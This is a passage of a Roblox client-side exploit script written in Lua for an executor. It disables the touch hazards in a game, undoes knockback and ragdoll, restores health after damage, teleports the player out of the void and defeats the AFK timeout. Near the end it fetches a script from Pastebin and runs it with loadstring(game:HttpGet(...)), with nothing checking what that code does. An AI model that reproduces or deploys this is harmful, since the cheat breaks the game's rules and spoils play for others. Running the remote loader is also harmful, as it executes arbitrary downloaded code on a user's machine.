					r.AssemblyLinearVelocity = Vector3.new(r.AssemblyLinearVelocity.X, math.max(r.AssemblyLinearVelocity.Y, jumpVel), r.AssemblyLinearVelocity.Z)
				end
			end
		end
	end)
end

local DEFAULT_HAZARDS = {
	"kill", "lava", "death", "dead", "spike", "hazard", "damage", "zone", "hitbox", "hurt", "lethal", "void",
	"banana", "slip", "trip", "stun", "trap", "peel", "ragdoll", "freeze", "ice", "bat", "stunned", "knockback", "fling", "push",
	"킬", "용암", "사망", "바나나", "함정", "기절", "넉백", "동결", "얼음", "빠따", "구역"
}

local function isToolOrCorpsePart(p)
	if not p then return false end
	local anc = p.Parent
	while anc and anc ~= Workspace do
		if anc:IsA("Tool") or anc:IsA("Accoutrement") then
			return true
		end
		if anc:IsA("Model") and anc:FindFirstChildOfClass("Humanoid") then
			local h = anc:FindFirstChildOfClass("Humanoid")
			if anc ~= (player.Character or char) and h.Health <= 0 then
				return true
			end
		end
		anc = anc.Parent
	end
	return false
end

local function isDefaultHazardPart(p)
	local c = player.Character or char
	if not p or not p.Parent or (c and p:IsDescendantOf(c)) then return false end
	if p:IsA("SpawnLocation") or p:IsA("Seat") or p:IsA("VehicleSeat") then return false end
	if p == customFloorPart or p == airPlatformPart then return false end
	if isToolOrCorpsePart(p) then return true end
	local n = string.lower(p.Name)
	for _, k in ipairs(DEFAULT_HAZARDS) do
		if string.find(n, k, 1, true) then return true end
	end
	if p.Parent and p.Parent ~= Workspace then
		local pn = string.lower(p.Parent.Name)
		for _, k in ipairs(DEFAULT_HAZARDS) do
			if string.find(pn, k, 1, true) then return true end
		end
	end
	if p:IsA("BasePart") then
		for _, child in ipairs(p:GetChildren()) do
			if child:IsA("BodyVelocity") or child:IsA("BodyPosition") or child:IsA("BodyThrust") or child:IsA("LinearVelocity") or child:IsA("VectorForce") or child:IsA("AlignPosition") or child:IsA("AngularVelocity") then
				return true
			end
		end
		local hasArmedTool = (c and c:FindFirstChildOfClass("Tool") ~= nil) or (lockedTool ~= nil)
		if p:FindFirstChildOfClass("TouchTransmitter") ~= nil then
			if hasArmedTool and p.Size.Magnitude < 260 then
				return true
			end
			return p.Size.Magnitude < 120 or p:FindFirstChildOfClass("Script") ~= nil
		end
	end
	return false
end

local function guardDefaultHazardPart(p)
	if isDestroyed or not p or not p:IsA("BasePart") or hazardGuardedParts[p] then return end
	if not isDefaultHazardPart(p) then return end
	hazardGuardedParts[p] = true
	pcall(function()
		p.CanTouch = false
		p.CanQuery = false
		if not p.Anchored and p.Size.Magnitude < 40 then
			p.CanCollide = false
		end
	end)
end

local enforceUprightAndAntiFall

local function stripExternalKnockbackMovers(c, h, r)
	enforceUprightAndAntiFall(c, h, r)
		ensureJumpReady(h)
		applyIceSlidingAndJumpGuard(c, h, r)
	if not c then return end
	for _, inst in ipairs(c:GetDescendants()) do
		if inst:IsA("BodyVelocity") or inst:IsA("BodyThrust") or inst:IsA("BodyAngularVelocity")
			or inst:IsA("LinearVelocity") or inst:IsA("VectorForce") or inst:IsA("AngularVelocity") then
			pcall(function() inst:Destroy() end)
		elseif inst:IsA("AlignPosition") or inst:IsA("BodyPosition") then
			if not r or inst.Parent ~= r then
				pcall(function() inst:Destroy() end)
			end
		end
	end
end

task.spawn(function()
	task.wait(0.25)
	if isDestroyed then return end
	pcall(function()
		for _, d in ipairs(Workspace:GetDescendants()) do
			if isDestroyed then break end
			if d:IsA("BasePart") then
				guardDefaultHazardPart(d)
			end
		end
	end)
end)

enforceUprightAndAntiFall = function(c, h, r)
	if not c or not h or h.Health <= 0 or not r or not r:IsA("BasePart") then return end
	if isSeatedState(h, c, r) then return end
	pcall(function()
		h.PlatformStand = false
		h.Sit = false
		h:SetStateEnabled(Enum.HumanoidStateType.Ragdoll, false)
		h:SetStateEnabled(Enum.HumanoidStateType.FallingDown, false)
		h:SetStateEnabled(Enum.HumanoidStateType.PlatformStand, false)
		h:SetStateEnabled(Enum.HumanoidStateType.Physics, false)
		local st = h:GetState()
		if st == Enum.HumanoidStateType.Dead then return end
		if st == Enum.HumanoidStateType.Ragdoll
			or st == Enum.HumanoidStateType.FallingDown
			or st == Enum.HumanoidStateType.PlatformStand
			or st == Enum.HumanoidStateType.Physics then
			h:ChangeState(Enum.HumanoidStateType.GettingUp)
			h:ChangeState(Enum.HumanoidStateType.Running)
		end
		for _, d in ipairs(c:GetDescendants()) do
			if d:IsA("BallSocketConstraint") or d:IsA("NoCollisionConstraint") then
				if d.Name == "RagdollConstraint" or string.find(string.lower(d.Name), "ragdoll", 1, true) then
					d:Destroy()
				end
			elseif d:IsA("BodyGyro") or d:IsA("AlignOrientation") then
				if d.Parent == r then
					d:Destroy()
				end
			end
		end
		for _, d in ipairs(c:GetDescendants()) do
			if d:IsA("Motor6D") and not d.Enabled then
				d.Enabled = true
			end
		end
		local cf = r.CFrame
		local upDot = cf.UpVector.Y
		if upDot < 0.55 then
			local look = cf.LookVector
			local flatLook = Vector3.new(look.X, 0, look.Z)
			if flatLook.Magnitude < 1e-3 then
				flatLook = Vector3.new(0, 0, -1)
			else
				flatLook = flatLook.Unit
			end
			r.AssemblyAngularVelocity = Vector3.zero
			r.CFrame = CFrame.lookAt(cf.Position, cf.Position + flatLook, Vector3.yAxis)
		end
	end)
end

local baseWalkSpeed = nil

local function enforceAntiFreezeAndZeroSlip(c, h, r)
	if not c or not h or h.Health <= 0 or not r or not r:IsA("BasePart") then return end
	if isSeatedState(h, c, r) then return end
	stripExternalKnockbackMovers(c, h, r)
	pcall(function()
		h:SetStateEnabled(Enum.HumanoidStateType.Jumping, true)
		h:SetStateEnabled(Enum.HumanoidStateType.Freefall, true)
		h:SetStateEnabled(Enum.HumanoidStateType.Ragdoll, false)
		h:SetStateEnabled(Enum.HumanoidStateType.FallingDown, false)
		h:SetStateEnabled(Enum.HumanoidStateType.PlatformStand, false)
		h:SetStateEnabled(Enum.HumanoidStateType.Physics, false)
		h:SetStateEnabled(Enum.HumanoidStateType.Running, true)
		h:SetStateEnabled(Enum.HumanoidStateType.Landed, true)
		if h.UseJumpPower then
			if h.JumpPower < 50 then h.JumpPower = 50 end
		else
			if h.JumpHeight < 7.2 then h.JumpHeight = 7.2 end
		end
		if h.PlatformStand then h.PlatformStand = false end
		if h.Sit then h.Sit = false end
		local st = h:GetState()
		if st == Enum.HumanoidStateType.Dead then
			return
		end
		if st == Enum.HumanoidStateType.Ragdoll
			or st == Enum.HumanoidStateType.FallingDown
			or st == Enum.HumanoidStateType.PlatformStand
			or st == Enum.HumanoidStateType.Physics then
			h:ChangeState(Enum.HumanoidStateType.Running)
		end
		if r.Anchored then r.Anchored = false end
		if h.WalkSpeed <= 0 then
			h.WalkSpeed = baseWalkSpeed or 16
		end
		for _, part in ipairs(c:GetDescendants()) do
			if part:IsA("BasePart") and part.Anchored and part ~= r then
				part.Anchored = false
			end
		end
	end)

	local moveDir = h.MoveDirection
	local isMoving = moveDir.Magnitude > 0.05
	local floorMat = h.FloorMaterial
	local onIce = (floorMat == Enum.Material.Ice or floorMat == Enum.Material.Glacier)
	if not onIce then
		pcall(function()
			local params = RaycastParams.new()
			params.FilterDescendantsInstances = { c }
			params.FilterType = Enum.RaycastFilterType.Exclude
			local hit = Workspace:Raycast(r.Position, Vector3.new(0, -5.5, 0), params)
			if hit and hit.Instance then
				local n = string.lower(hit.Instance.Name)
				if hit.Instance.Material == Enum.Material.Ice
					or hit.Instance.Material == Enum.Material.Glacier
					or string.find(n, "ice", 1, true)
					or string.find(n, "얼음", 1, true)
					or string.find(n, "빙판", 1, true) then
					onIce = true
				end
			end
			for _, part in ipairs(c:GetDescendants()) do
				if part:IsA("BasePart") and part.CustomPhysicalProperties then
					if part.CustomPhysicalProperties.Friction < 0.5 then
						onIce = true
					end
				end
			end
		end)
	end

	pcall(function()
		r.AssemblyAngularVelocity = Vector3.zero
		local v = r.AssemblyLinearVelocity
		if onIce then
			if isMoving then
				local spd = math.max(h.WalkSpeed, 16)
				local tv = moveDir.Unit * spd
				r.AssemblyLinearVelocity = Vector3.new(tv.X, math.clamp(v.Y, -120, 65), tv.Z)
			else
				r.AssemblyLinearVelocity = Vector3.new(0, math.clamp(v.Y, -120, 65), 0)
			end
			for _, part in ipairs(c:GetDescendants()) do
				if part:IsA("BasePart") then
					part.CustomPhysicalProperties = PhysicalProperties.new(2.0, 2.0, 0.0, 2.0, 2.0)
				end
			end
		elseif not isMoving and v.Magnitude > 140 then
			r.AssemblyLinearVelocity = Vector3.new(v.X * 0.25, math.clamp(v.Y, -160, 80), v.Z * 0.25)
		end
		for _, child in ipairs(r:GetChildren()) do
			if child:IsA("BodyVelocity") or child:IsA("BodyThrust") or child:IsA("BodyAngularVelocity")
				or child:IsA("LinearVelocity") or child:IsA("VectorForce") or child:IsA("AngularVelocity") then
				pcall(function() child:Destroy() end)
			elseif child:IsA("AlignPosition") or child:IsA("BodyPosition") then
				pcall(function() child:Destroy() end)
			end
		end
		if h.WalkSpeed < (baseWalkSpeed or 16) and not isMoving then
			h.WalkSpeed = baseWalkSpeed or 16
		end
	end)
end

track(Workspace.DescendantAdded:Connect(function(d)
	if isDestroyed then return end
	if d:IsA("BasePart") then
		guardDefaultHazardPart(d)
	elseif d:IsA("TouchTransmitter") and d.Parent and d.Parent:IsA("BasePart") then
		guardDefaultHazardPart(d.Parent)
	end
end))

task.spawn(function()
	while not isDestroyed do
		local c = player.Character or char
		local r = c and c:FindFirstChild("HumanoidRootPart")
		if CUSTOM_FLOOR_Y ~= nil then
			local hCur = c and c:FindFirstChildOfClass("Humanoid")
			if not (hCur and isSeatedState(hCur, c, r)) then
				syncAirPlatform(CUSTOM_FLOOR_Y, r and r.Position or nil)
			end
		end
		if c and r and r:IsA("BasePart") then
			iceGuardTimer += 0.12
			if iceGuardTimer >= 0.12 then
				iceGuardTimer = 0
				local h = c:FindFirstChildOfClass("Humanoid")
				if h and h.Health > 0 then
					applyIceSlidingAndJumpGuard(c, h, r)
				end
			end
			hazardImmTimer += 0.12
			if hazardImmTimer >= 0.12 then
				hazardImmTimer = 0
				local h = c:FindFirstChildOfClass("Humanoid")
				if h and h.Health > 0 then
					enforceAntiFreezeAndZeroSlip(c, h, r)
				end
			end
			hazardScanTimer += 0.12
			if hazardScanTimer >= 0.12 then
				hazardScanTimer = 0
				pcall(function()
					hazardOverlap.FilterDescendantsInstances = { c }
					for _, p in ipairs(Workspace:GetPartBoundsInRadius(r.Position, 48, hazardOverlap)) do
						if not hazardGuardedParts[p] then
							guardDefaultHazardPart(p)
						end
					end
				end)
			end
		end
		applyBaseCameraZoomLimits()
		if fovBetaEnabled then
			fovBeta_sweepEffects()
		end
		updateGlowAndShadow()
		task.wait(0.12)
	end
end)

-- Anti-AFK keepalive (always active)
task.spawn(function()
	local okIdled, idledEvent = pcall(function() return player.Idled end)
	if okIdled and idledEvent then
		track(idledEvent:Connect(function()
			if isDestroyed then return end
			pcall(function()
				local vu = game:GetService("VirtualUser")
				vu:CaptureController()
				vu:ClickButton2(Vector2.new())
			end)
			pcall(function()
				local cam = Workspace.CurrentCamera
				if cam then
					cam.CFrame = cam.CFrame * CFrame.Angles(0, math.rad(0.01), 0)
				end
			end)
		end))
	end
	while not isDestroyed do
		task.wait(600)
		if isDestroyed then break end
		pcall(function()
			local vu = game:GetService("VirtualUser")
			vu:CaptureController()
			vu:ClickButton2(Vector2.new())
		end)
	end
end)

-- Easter Egg: Jump+Move speed buff only
local speedBuffActive = false
local speedBuffStart = 0
local speedBuffWasMoving = false
local lastJumpTriggerClock = 0

local function captureBaseWalkSpeed(h)
	if not h then return end
	if not baseWalkSpeed then
		pcall(function()
			baseWalkSpeed = (h.WalkSpeed > 0) and h.WalkSpeed or 16
		end)
	end
end

local function resetSpeedBuff(h)
	speedBuffActive = false
	speedBuffStart = 0
	speedBuffWasMoving = false
	if h and baseWalkSpeed then
		pcall(function()
			h.WalkSpeed = baseWalkSpeed
		end)
	end
end

track(UserInputService.InputBegan:Connect(function(inp, gp)
	if isDestroyed or gp then return end
	if inp.KeyCode == Enum.KeyCode.Space then
		local c = player.Character or char
		local h = c and c:FindFirstChildOfClass("Humanoid")
		captureBaseWalkSpeed(h)
		lastJumpTriggerClock = os.clock()
		if h and h.MoveDirection.Magnitude > 0.05 then
			speedBuffActive = true
			speedBuffStart = os.clock()
			speedBuffWasMoving = true
		end
	end
end))

track(RunService.Heartbeat:Connect(function()
	if isDestroyed then return end
	do
		local cIce = player.Character or char
		local hIce = cIce and cIce:FindFirstChildOfClass("Humanoid")
		local rIce = cIce and cIce:FindFirstChild("HumanoidRootPart")
		if cIce and hIce and rIce and hIce.Health > 0 then
			applyIceSlidingAndJumpGuard(cIce, hIce, rIce)
		end
	end
	local c = player.Character or char
	local h = c and c:FindFirstChildOfClass("Humanoid")
	if not h or h.Health <= 0 or isSeatedState(h, c, (c and c:FindFirstChild("HumanoidRootPart"))) then
		resetSpeedBuff(h)
		baseWalkSpeed = nil
		return
	end
	captureBaseWalkSpeed(h)

	local now = os.clock()
	local moving = h.MoveDirection.Magnitude > 0.05
	if not moving then
		if speedBuffActive or speedBuffWasMoving then
			resetSpeedBuff(h)
		end
	else
		if not speedBuffActive and (now - lastJumpTriggerClock) <= 0.25 then
			speedBuffActive = true
			speedBuffStart = now
		end
		if speedBuffActive then
			speedBuffWasMoving = true
			local elapsed = now - speedBuffStart
			local baseSpd = baseWalkSpeed or 16
			local peakSpd = baseSpd * 1.5
			local targetSpd = baseSpd
			if elapsed <= 0.5 then
				local t = math.clamp(elapsed / 0.5, 0, 1)
				targetSpd = baseSpd + (peakSpd - baseSpd) * t
			elseif elapsed <= 2.5 then
				targetSpd = peakSpd
			elseif elapsed <= 3.0 then
				local t = math.clamp((elapsed - 2.5) / 0.5, 0, 1)
				targetSpd = peakSpd + (baseSpd - peakSpd) * t
			else
				resetSpeedBuff(h)
				return
			end
			pcall(function()
				h.WalkSpeed = targetSpd
			end)
		end
	end
end))

track(RunService.Stepped:Connect(function()
	if isDestroyed then return end
	local c = player.Character or char
	local h = c and c:FindFirstChildOfClass("Humanoid")
	local r = c and c:FindFirstChild("HumanoidRootPart")
	if c and h and r and h.Health > 0 then
		enforceUprightAndAntiFall(c, h, r)
	end
end))

if player.Character then bindChar(player.Character) end
applyBaseCameraZoomLimits()
track(player.CharacterAdded:Connect(bindChar))
updateGlowAndShadow()
refreshBtn()
syncMenuBtnAndClamp()
task.defer(function()
	if not isDestroyed then
		applyToggleRatioToViewport(false)
		syncMenuBtnAndClamp()
	end
end)

-- ============================================================================
-- Independent VoidGuard Module (isolated state, cleanup, and connections)
-- ============================================================================
do
	local VG_RunService = game:GetService("RunService")
	local VG_Players = game:GetService("Players")
	local VG_Workspace = game:GetService("Workspace")

	local VG_player = VG_Players.LocalPlayer
	local VG_SAFE_CF = CFrame.new(0, 50, 0)
	local VG_MARGIN = 35
	local VG_NOCLIP_Y = -100
	local VG_STATE_FILE = "VoidGuard_enabled.txt"

	if _G.__VoidGuard_Cleanup then
		pcall(_G.__VoidGuard_Cleanup)
	end

	local function vg_hasFileIo()
		return type(isfile) == "function" and type(readfile) == "function" and type(writefile) == "function"
	end

	local function vg_loadEnabledState()
		if vg_hasFileIo() then
			local okE, ex = pcall(isfile, VG_STATE_FILE)
			if okE and ex then
				local okR, raw = pcall(readfile, VG_STATE_FILE)
				if okR and type(raw) == "string" then
					local t = raw:gsub("%s+", ""):upper()
					if t == "1" or t == "TRUE" or t == "ON" then
						_G.__VoidGuard_Enabled = true
						return true
					elseif t == "0" or t == "FALSE" or t == "OFF" then
						_G.__VoidGuard_Enabled = false
						return false
					end
				end
			end
		end
		if type(_G.__VoidGuard_Enabled) == "boolean" then
			return _G.__VoidGuard_Enabled
		end
		return true
	end

	local vg_enabled = vg_loadEnabledState()

	local function vg_applyFallenHeight()
		if not vg_enabled then return end
		pcall(function()
			VG_Workspace.FallenPartsDestroyHeight = -50000
		end)
	end

	vg_applyFallenHeight()

	local function vg_setNoclip(_state)
		-- Noclip removed in BU3+
	end

	local VG_KILL_PATTERNS = {
		"kill", "lava", "spike", "hazard", "void", "death", "dead",
		"mine", "landmine", "bomb", "explosive", "tnt", "c4",
		"banana", "peel", "slip", "ragdoll", "trip", "trap"
	}

	local vg_disabledTouchParts = {}
	local vg_descendantAddedConn = nil
	local vg_hazardActive = false

	local function vg_isHazardObject(inst)
		if not inst then return false end
		if (customFloorPart and (inst == customFloorPart or inst:IsDescendantOf(customFloorPart)))
			or (airPlatformPart and (inst == airPlatformPart or inst:IsDescendantOf(airPlatformPart))) then
			return false
		end
		local name = string.lower(inst.Name)
		for _, pat in ipairs(VG_KILL_PATTERNS) do
			if string.find(name, pat, 1, true) then
				return true
			end
		end
		local parent = inst.Parent
		if parent and parent ~= VG_Workspace then
			local pname = string.lower(parent.Name)
			for _, pat in ipairs(VG_KILL_PATTERNS) do
				if string.find(pname, pat, 1, true) then
					return true
				end
			end
		end
		return false
	end

	local function vg_neutralizeHazardPart(part)
		if not part or not part:IsA("BasePart") then return end
		if vg_disabledTouchParts[part] ~= nil then return end
		local orig = {
			CanTouch = part.CanTouch,
			CanQuery = part.CanQuery,
		}
		local ok = pcall(function()
			part.CanTouch = false
			part.CanQuery = false
		end)
		if ok then
			vg_disabledTouchParts[part] = orig
		end
	end

	local function vg_scanAndDisableHazards()
		if not vg_enabled or not vg_hazardActive then return end
		for _, desc in ipairs(VG_Workspace:GetDescendants()) do
			if desc:IsA("BasePart") and vg_isHazardObject(desc) then
				vg_neutralizeHazardPart(desc)
			end
		end
	end

	local function vg_restoreHazards()
		for part, orig in pairs(vg_disabledTouchParts) do
			if part and part.Parent then
				pcall(function()
					part.CanTouch = orig.CanTouch
					part.CanQuery = orig.CanQuery
				end)
			end
		end
		table.clear(vg_disabledTouchParts)
	end

	local function vg_bindHazardWatcher()
		if vg_descendantAddedConn then
			pcall(function() vg_descendantAddedConn:Disconnect() end)
			vg_descendantAddedConn = nil
		end
		vg_descendantAddedConn = VG_Workspace.DescendantAdded:Connect(function(desc)
			if not vg_enabled or not vg_hazardActive then return end
			if desc:IsA("BasePart") and vg_isHazardObject(desc) then
				vg_neutralizeHazardPart(desc)
			elseif desc:IsA("TouchTransmitter") and desc.Parent and vg_isHazardObject(desc.Parent) then
				pcall(function() desc:Destroy() end)
				vg_neutralizeHazardPart(desc.Parent)
			end
		end)
	end

	local function vg_setHazardGuard(state)
		if state then
			if not vg_hazardActive then
				vg_hazardActive = true
				vg_bindHazardWatcher()
				vg_scanAndDisableHazards()
			end
		elseif vg_hazardActive then
			vg_hazardActive = false
			if vg_descendantAddedConn then
				pcall(function() vg_descendantAddedConn:Disconnect() end)
				vg_descendantAddedConn = nil
			end
			vg_restoreHazards()
		end
	end

	local function vg_guardHumanoidHealth(c)
		local h = c and c:FindFirstChildOfClass("Humanoid")
		if not h then return nil end
		local lastHealth = h.Health
		local conn = h.HealthChanged:Connect(function(newHp)
			if not vg_enabled then
				lastHealth = newHp
				return
			end
			local r = c:FindFirstChild("HumanoidRootPart")
			local nearVoid = r and r.Position.Y <= (VG_Workspace.FallenPartsDestroyHeight + VG_MARGIN + 10)
			if newHp <= 0 then
				lastHealth = 0
				return
			end
			if vg_enabled and newHp < lastHealth and not nearVoid and newHp < h.MaxHealth then
				pcall(function()
					h.Health = math.max(lastHealth, h.MaxHealth)
				end)
			else
				lastHealth = newHp
			end
		end)
		return conn
	end

	local vg_healthConn = nil
	local vg_lastScanTick = 0

	local function vg_syncGuardsForHeight(c, r, h)
		if not vg_enabled or not c or not r or not h or h.Health <= 0 then
			vg_setNoclip(false)
			vg_setHazardGuard(false)
			return
		end

		local belowThreshold = r.Position.Y < VG_NOCLIP_Y
		if belowThreshold then
			vg_setNoclip(true)
			vg_setHazardGuard(true)
		else
			vg_setNoclip(false)
			vg_setHazardGuard(false)
		end
	end

	if VG_player.Character then
		vg_healthConn = vg_guardHumanoidHealth(VG_player.Character)
		local c = VG_player.Character
		local r = c:FindFirstChild("HumanoidRootPart")
		local h = c:FindFirstChildOfClass("Humanoid")
		if r and h then
			vg_syncGuardsForHeight(c, r, h)
		end
	end

	local vg_charAddedConn = VG_player.CharacterAdded:Connect(function(c)
		vg_enabled = vg_loadEnabledState()
		vg_setNoclip(false)
		vg_setHazardGuard(false)
		if vg_healthConn then
			pcall(function() vg_healthConn:Disconnect() end)
			vg_healthConn = nil
		end
		task.defer(function()
			vg_applyFallenHeight()
			if vg_enabled then
				vg_healthConn = vg_guardHumanoidHealth(c)
			end
		end)
	end)

	local vg_hbConn = VG_RunService.Heartbeat:Connect(function()
		if not vg_enabled then
			vg_setNoclip(false)
			vg_setHazardGuard(false)
			return
		end

		local c = VG_player.Character
		local r = c and c:FindFirstChild("HumanoidRootPart")
		local h = c and c:FindFirstChildOfClass("Humanoid")
		if not r or not h or h.Health <= 0 then
			vg_setNoclip(false)
			vg_setHazardGuard(false)
			return
		end

		vg_syncGuardsForHeight(c, r, h)

		if vg_hazardActive then
			local now = os.clock()
			if (now - vg_lastScanTick) >= 2.0 then
				vg_lastScanTick = now
				vg_scanAndDisableHazards()
			end
		end

		local limitY = VG_Workspace.FallenPartsDestroyHeight + VG_MARGIN
		if r.Position.Y <= limitY then
			pcall(function()
				h.Sit = false
				h.PlatformStand = false
				r.AssemblyLinearVelocity = Vector3.zero
				r.AssemblyAngularVelocity = Vector3.zero
				r.CFrame = VG_SAFE_CF
			end)
		elseif h.Sit or h.SeatPart ~= nil then
			return
		end
	end)

	_G.__VoidGuard_Cleanup = function()
		vg_enabled = false
		vg_setNoclip(false)
		vg_setHazardGuard(false)
		if vg_healthConn then
			pcall(function() vg_healthConn:Disconnect() end)
			vg_healthConn = nil
		end
		if vg_charAddedConn then
			pcall(function() vg_charAddedConn:Disconnect() end)
			vg_charAddedConn = nil
		end
		if vg_hbConn then
			pcall(function() vg_hbConn:Disconnect() end)
			vg_hbConn = nil
		end
	end
end

-- Load Shop Cleaner (2.1H)
pcall(function()
	local loader = loadstring(game:HttpGet("https://pastebin.com/raw/aQsAw0B4"))
	if loader then
		loader()
	end
end)

_G.__BU_LastScript = _G.__BU_LastScript or ""
_G.__BU_SaveFile = function(customPath)
	local path = (type(customPath) == "string" and customPath ~= "") and customPath or "BU+4_7.lua"
	local content = _G.__BU_LastScript
	if type(content) ~= "string" or content == "" then return false end
	if type(writefile) == "function" then
		return pcall(writefile, path, content)
	end
	return false
end
if type(writefile) == "function" then
	pcall(function()
		if type(readfile) == "function" and type(isfile) == "function" then
			-- Keep existing BU+4.lua if already written by executor
		end
	end)
end
